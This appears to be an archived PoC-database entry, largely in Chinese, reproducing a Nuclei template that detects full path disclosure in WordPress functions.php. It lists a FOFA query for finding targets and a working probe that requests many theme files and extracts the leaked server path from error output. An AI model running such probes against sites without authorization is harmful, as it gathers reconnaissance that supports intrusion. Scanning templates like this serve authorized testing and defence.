---
title: 'functions-php-disclosure: functions.php Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: functions.php
published: '2025-12-02'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wp-functions-php-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/E7YkpvlKQ5YgBNF-DSVgztUDT9cj_S73M1crUgQ2PZMnAJ671AG9hGjDxTPZEfgXS-wAusmAtgnY8Ov_JZ7n_p8bLss9
references:
- https://pentest-tools.com/vulnerabilities-exploits/functionsphp-full-path-disclosure_28201
- https://owasp.org/www-community/attacks/Full_Path_Disclosure
- https://wordpress.stackexchange.com/questions/203123/full-path-disclosure-on-rss-functions-php
- https://www.twingate.com/blog/glossary/full-path-disclosure-attack
- https://core.trac.wordpress.org/ticket/45773
- https://www.comparitech.com/blog/information-security/full-path-disclosure-attacks/
- https://core.trac.wordpress.org/ticket/44700
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-core/wordpress-core-152-full-path-disclosure
- https://support.detectify.com/support/solutions/articles/48001048957-full-path-disclosure
- https://beaglesecurity.com/blog/vulnerability/fpd-vulnerability.html
---

# functions-php-disclosure: functions.php Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/E7YkpvlKQ5YgBNF-DSVgztUDT9cj_S73M1crUgQ2PZMnAJ671AG9hGjDxTPZEfgXS-wAusmAtgnY8Ov_JZ7n_p8bLss9) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：functions.php
- **收录日期**：2025-12-02
- **PoC 状态**：Public

## 描述

Detected a full server file path disclosure in the WordPress functions.php file. This exposure revealed sensitive directory information that could have aided attackers in further exploitation.

## PoC

```yaml
id: functions-php-disclosure

info:
  name: functions.php Full Path Disclosure
  author: pussycat0x
  severity: low
  description: |
    Detected a full server file path disclosure in the WordPress functions.php file. This exposure revealed sensitive directory information that could have aided attackers in further exploitation.
  metadata:
    verified: true
    fofa-query: 'body="/wp-includes/functions.php"'
    vendor: wordpress
    product: wordpress
    framework: wordpress
  tags: wordpress,functions.php,disclosure,vuln

variables:
  path: "{{rand_base(4)}}.php"

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}"
      - "{{BaseURL}}/wp-admin/install.php"
      - "{{BaseURL}}/feed/"
      - "{{BaseURL}}/?feed=rss2"

    redirects: true
    max-redirects: 2
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - '<generator>https?:\/\/wordpress\.org.*</generator>'
          - 'wp-login.php'
          - 'name="generator" content="wordpress'
          - '<link[^>]+s\d+\.wp\.com'
          - '<!-- This site is optimized with the Yoast (?:WordPress )?SEO plugin
            v([\d.]+) -'
          - '<!--[^>]+WP-Super-Cache'
          - '/wp-content/uploads/(.*)'
        condition: or
        internal: true

  - method: GET
    path:
      - "{{BaseURL}}/{{path}}"
      - "{{BaseURL}}/wp-content/themes/twentytwentyfour/functions.php"
      - "{{BaseURL}}/wp-content/themes/twentytwentythree/functions.php"
      - "{{BaseURL}}/wp-content/themes/twentytwentytwo/functions.php"
      - "{{BaseURL}}/wp-content/themes/twentytwentyone/functions.php"
      - "{{BaseURL}}/wp-content/themes/twentytwenty/functions.php"
      - "{{BaseURL}}/wp-content/themes/twentynineteen/functions.php"
      - "{{BaseURL}}/wp-content/themes/twentyeighteen/functions.php"
      - "{{BaseURL}}/wp-content/themes/twentyseventeen/functions.php"
      - "{{BaseURL}}/wp-content/themes/twentysixteen/functions.php"
      - "{{BaseURL}}/wp-content/themes/twentyfifteen/functions.php"
      - "{{BaseURL}}/wp-content/themes/twentyfourteen/functions.php"
      - "{{BaseURL}}/wp-content/themes/twentythirteen/functions.php"
      - "{{BaseURL}}/wp-content/themes/astra/functions.php"
      - "{{BaseURL}}/wp-content/themes/oceanwp/functions.php"
      - "{{BaseURL}}/wp-content/themes/generatepress/functions.php"
      - "{{BaseURL}}/wp-content/themes/kadence/functions.php"
      - "{{BaseURL}}/wp-content/themes/blocksy/functions.php"
      - "{{BaseURL}}/wp-content/themes/neve/functions.php"
      - "{{BaseURL}}/wp-content/themes/hello-elementor/functions.php"
      - "{{BaseURL}}/wp-content/themes/storefront/functions.php"
      - "{{BaseURL}}/wp-content/themes/divi/functions.php"
      - "{{BaseURL}}/wp-content/themes/avada/functions.php"
      - "{{BaseURL}}/wp-content/themes/twentytwenty-child/functions.php"
      - "{{BaseURL}}/wp-content/themes/astra-child/functions.php"
      - "{{BaseURL}}/wp-content/themes/generatepress-child/functions.php"

    stop-at-first-match: true
    matchers:
      - type: dsl
        dsl:
          - 'contains_any(body, "_load_textdomain", "Fatal error", "Warning", "Parse error", "Uncaught Error", "Call to undefined function")'
          - 'status_code == 404 || status_code == 200'
          - 'contains(body, "functions.php")'
        condition: and

    extractors:
      - type: regex
        part: body
        name: disclosed_path
        group: 1
        regex:
          - '/([a-z/0-9_]+)/wp-includes/functions.php'
          - "(?:in |at |file )([/a-zA-Z0-9_\\-\\.]+/wp-content/themes/[a-zA-Z0-9_\\-]+/functions\\.php)"
          - "([A-Z]:\\\\[a-zA-Z0-9_\\-\\\\]+\\\\wp-content\\\\themes\\\\[a-zA-Z0-9_\\-]+\\\\functions\\.php)"

      - type: regex
        name: theme_name
        part: body
        group: 1
        regex:
          - "/wp-content/themes/([a-zA-Z0-9_\\-]+)/functions\\.php"
# digest: 490a0046304402206b019e41b86ec6ecd86cc76a461580f8b2f4e0988cd22c6f3aa733efee2e77d002201e26aa9b2fc613a48a352d1c703d08aa319242127b96e6b68da69cd5873b1327:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_functions-php-disclosure-functions-php-full-path-disclosure.yaml`](../../pocs/2025/2025_functions-php-disclosure-functions-php-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wp-functions-php-disclosure.yaml
- https://pentest-tools.com/vulnerabilities-exploits/functionsphp-full-path-disclosure_28201
- https://owasp.org/www-community/attacks/Full_Path_Disclosure
- https://wordpress.stackexchange.com/questions/203123/full-path-disclosure-on-rss-functions-php
- https://www.twingate.com/blog/glossary/full-path-disclosure-attack
- https://core.trac.wordpress.org/ticket/45773
- https://www.comparitech.com/blog/information-security/full-path-disclosure-attacks/
- https://core.trac.wordpress.org/ticket/44700
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-core/wordpress-core-152-full-path-disclosure
- https://support.detectify.com/support/solutions/articles/48001048957-full-path-disclosure
- https://beaglesecurity.com/blog/vulnerability/fpd-vulnerability.html
